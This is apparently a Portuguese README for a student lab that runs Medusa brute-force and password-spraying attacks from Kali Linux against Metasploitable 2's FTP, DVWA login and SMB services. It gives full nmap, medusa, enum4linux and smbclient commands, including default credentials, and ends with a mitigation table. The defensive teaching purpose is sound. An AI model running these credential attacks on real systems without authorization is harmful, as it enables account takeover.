# 🔐 Simulação de Ataques de Força Bruta com Medusa (Kali Linux + Metasploitable 2)

Projeto prático desenvolvido para simular cenários reais de ataque de força bruta e *password spraying* em ambiente controlado, validar acessos obtidos e documentar medidas de prevenção e mitigação.

---

## 🎯 Objetivos
- Configurar um laboratório isolado com **VirtualBox** em rede **Host-Only**.
- Executar testes de força bruta com **Medusa** contra **FTP**, **formulário web (DVWA)** e **SMB**.
- Realizar enumeração de usuários no protocolo SMB antes do *password spraying*.
- Validar os acessos obtidos e propor medidas defensivas para cada cenário.

---

## 🖥️ Topologia e Ambiente do Laboratório

| Máquina Virtual | Sistema / Serviço | Rede VirtualBox | IP Exemplo |
| :--- | :--- | :--- | :--- |
| **Atacante** | Kali Linux (Medusa, Nmap, Enum4linux) | Host-Only Adapter | `192.168.56.102` |
| **Alvo** | Metasploitable 2 (FTP, DVWA, SMB) | Host-Only Adapter | `192.168.56.101` |

### Verificação inicial de conectividade e portas
```bash
ping -c 3 192.168.56.101
nmap -sV -p 21,80,139,445 192.168.56.101
```
> 📸 *Evidência:* `images/01-nmap-scan.png`

---

## 📂 Estrutura do Repositório

```text
├── README.md
├── wordlists/
│   ├── users.txt
│   ├── passwords.txt
│   └── smb_users.txt
└── images/
    ├── 01-nmap-scan.png
    ├── 02-medusa-ftp.png
    ├── 03-medusa-dvwa.png
    └── 04-medusa-smb.png
```

---

## 🚀 Cenários Executados

### 1. Força Bruta em FTP
Teste de combinações de usuários e senhas contra o serviço FTP (porta `21`).

```bash
medusa -h 192.168.56.101 -U wordlists/users.txt -P wordlists/passwords.txt -M ftp -t 4
```

**Validação de acesso:**
```bash
ftp 192.168.56.101
# Autenticação com as credenciais descobertas e listagem com `ls`
```
> 📸 *Evidência:* `images/02-medusa-ftp.png`

---

### 2. Automação de Tentativas em Formulário Web (DVWA)
Teste automatizado contra a tela de login do **DVWA** (`http://192.168.56.101/dvwa/login.php`) com nível de segurança configurado em **Low**.

```bash
medusa -h 192.168.56.101 -u admin -P wordlists/passwords.txt -M web-form \
  -m FORM:"dvwa/login.php" \
  -m DENY-SIGNAL:"Login failed" \
  -m FORM-DATA:"post?username=&password=&Login=Login"
```

**Validação de acesso:**
Acesso realizado via navegador em `http://192.168.56.101/dvwa/` utilizando a credencial obtida.
> 📸 *Evidência:* `images/03-medusa-dvwa.png`

---

### 3. Enumeração de Usuários e Password Spraying em SMB
Primeiro foi feita a enumeração de contas válidas no serviço SMB (portas `139`/`445`):

```bash
enum4linux -U 192.168.56.101
```
Os usuários identificados foram salvos em `wordlists/smb_users.txt`. Em seguida, aplicou-se *password spraying* (uma senha comum por rodada contra múltiplos usuários, reduzindo risco de bloqueio):

```bash
medusa -h 192.168.56.101 -U wordlists/smb_users.txt -p 123456 -M smbnt -t 2
medusa -h 192.168.56.101 -U wordlists/smb_users.txt -p password -M smbnt -t 2
medusa -h 192.168.56.101 -U wordlists/smb_users.txt -p msfadmin -M smbnt -t 2
```

**Validação de acesso:**
```bash
smbclient -L //192.168.56.101 -U msfadmin%msfadmin
```
> 📸 *Evidência:* `images/04-medusa-smb.png`

---

## 🛡️ Recomendações de Mitigação

| Vetor | Risco Observado | Medidas de Prevenção |
| :--- | :--- | :--- |
| **Geral** | Senhas fracas e credenciais padrão | Política de senhas fortes, remoção de contas padrão, uso de **MFA** e menor privilégio. |
| **FTP** | Tráfego em texto claro e tentativas ilimitadas | Migrar para **SFTP/FTPS**, configurar **Fail2Ban** e desativar login anônimo. |
| **Web (DVWA)** | Automação de login sem bloqueio | Aplicar **Rate Limiting**, bloqueio temporário após falhas, **CAPTCHA**, proteção **CSRF** e **WAF/HTTPS**. |
| **SMB** | Enumeração anônima e *password spraying* | Desabilitar **SMBv1**, restringir enumeração anônima, aplicar **Account Lockout** e filtrar portas `139/445` via firewall. |

---

## ⚠️ Aviso Legal
Este projeto foi realizado exclusivamente em ambiente de laboratório local e isolado, com fins educacionais.
